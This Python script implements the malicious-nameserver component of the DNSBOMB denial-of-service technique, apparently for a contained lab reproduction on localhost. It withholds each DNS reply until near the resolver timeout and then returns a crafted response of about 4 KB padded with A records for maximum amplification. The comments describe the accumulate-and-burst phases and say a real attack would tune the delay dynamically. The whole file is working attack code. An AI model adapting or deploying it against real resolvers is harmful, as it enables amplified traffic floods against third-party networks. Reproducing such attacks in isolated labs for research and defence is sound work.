#!/usr/bin/env python3
"""
nameserver_delay.py
Simulates an attacker-controlled authoritative nameserver.

DNSBOMB mechanism exploited:
  The nameserver deliberately withholds the DNS response until
  just before the resolver's query timeout expires. This ensures
  that when the response IS sent, the resolver has already
  accumulated the maximum number of pending client queries and
  will burst all responses simultaneously (concentration phase).

Listens on UDP 127.0.0.1:5353 inside the reflector container.
"""

import socket
import struct
import threading
import time
import logging

logging.basicConfig(
    level=logging.INFO,
    format="[NS-DELAY %(asctime)s] %(message)s",
    datefmt="%H:%M:%S"
)

# ── Configuration ──────────────────────────────────────────────────
LISTEN_ADDR   = "127.0.0.1"
LISTEN_PORT   = 5353

# How long to hold before responding (seconds).
# Set to just under Unbound's resolver-query-timeout (10 s).
# In a real attack this would be dynamically tuned.
HOLD_SECONDS  = 2.0

# Size of the DNS response payload to return.
# 4096 bytes saturates EDNS0 and maximises amplification.
TARGET_RESPONSE_BYTES = 4096

# The local zone we're authoritative for
ZONE = b"bomb.lab."
# ──────────────────────────────────────────────────────────────────

def build_large_dns_response(query_data: bytes) -> bytes:
    """
    Constructs a crafted DNS response that fills the EDNS0 buffer.
    Parses the query's transaction ID (TXID) and mirrors the
    question section, then pads the answer section with many
    A records to approach TARGET_RESPONSE_BYTES.
    """
    if len(query_data) < 12:
        return b""

    txid = query_data[:2]

    # Find end of question section
    # Question starts at offset 12.
    # We need to skip the domain name (labels).
    ptr = 12
    try:
        while ptr < len(query_data):
            label_len = query_data[ptr]
            if label_len == 0:
                ptr += 1
                break
            ptr += label_len + 1
        
        # After name, there are 4 bytes (QTYPE and QCLASS)
        question_end = ptr + 4
        if question_end > len(query_data):
            return b""
        question_section = query_data[12:question_end]
    except IndexError:
        return b""

    # DNS response flags: QR=1, AA=1, RD=1, RA=1, RCODE=0
    flags = struct.pack("!H", 0x8580)

    # Echo question count
    qdcount = struct.pack("!H", 1)
    
    # Header(12) + Question + Answer Section + OPT RR(11)
    overhead = 12 + len(question_section) + 11
    # Each compressed A record is 16 bytes
    num_answers = (TARGET_RESPONSE_BYTES - overhead) // 16
    num_answers = max(0, min(num_answers, 250))
    
    ancount = struct.pack("!H", num_answers)
    nscount = struct.pack("!H", 0)
    arcount = struct.pack("!H", 1) # 1 for OPT RR

    header = txid + flags + qdcount + ancount + nscount + arcount

    # Build answer section: repeated A records
    answer_section = b""
    for i in range(num_answers):
        # Name pointer back to question at offset 12
        name_ptr = b"\xc0\x0c"
        # Type A, Class IN, TTL 60, RDLENGTH 4
        rr_meta = struct.pack("!HHIH", 1, 1, 60, 4)
        # IP address: 10.30.0.i
        ip = struct.pack("!BBBB", 10, 30, 0, i % 256)
        answer_section += name_ptr + rr_meta + ip

    # OPT RR (EDNS0) - Payload size 4096, RCODE 0, Version 0, Flags 0, RDLEN 0
    opt_rr = b"\x00" + struct.pack("!HHIH", 41, 4096, 0, 0)

    response = header + question_section + answer_section + opt_rr
    return response

def handle_query(sock: socket.socket,
                 data: bytes,
                 addr: tuple) -> None:
    """
    Handles one DNS query from Unbound.
    Sleeps for HOLD_SECONDS then sends the crafted large response.
    This is the accumulation-enabling delay.
    """
    logging.info(
        f"[ACCUMULATE] Query from {addr} — holding for "
        f"{HOLD_SECONDS}s (mimics attacker NS delay)"
    )

    time.sleep(HOLD_SECONDS)

    response = build_large_dns_response(data)
    if response:
        sock.sendto(response, addr)
        logging.info(
            f"[CONCENTRATE] Released {len(response)}-byte response "
            f"to {addr} after {HOLD_SECONDS}s hold"
        )
    else:
        logging.error(f"Failed to build response for {addr}")

def main():
    sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    sock.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    sock.bind((LISTEN_ADDR, LISTEN_PORT))

    logging.info(
        f"Delay nameserver listening on "
        f"{LISTEN_ADDR}:{LISTEN_PORT} | "
        f"hold={HOLD_SECONDS}s | "
        f"response_size={TARGET_RESPONSE_BYTES}B"
    )

    while True:
        try:
            data, addr = sock.recvfrom(65535)
            t = threading.Thread(
                target=handle_query,
                args=(sock, data, addr),
                daemon=True
            )
            t.start()
        except KeyboardInterrupt:
            break
        except Exception as e:
            logging.error(f"Error: {e}")

    sock.close()

if __name__ == "__main__":
    main()
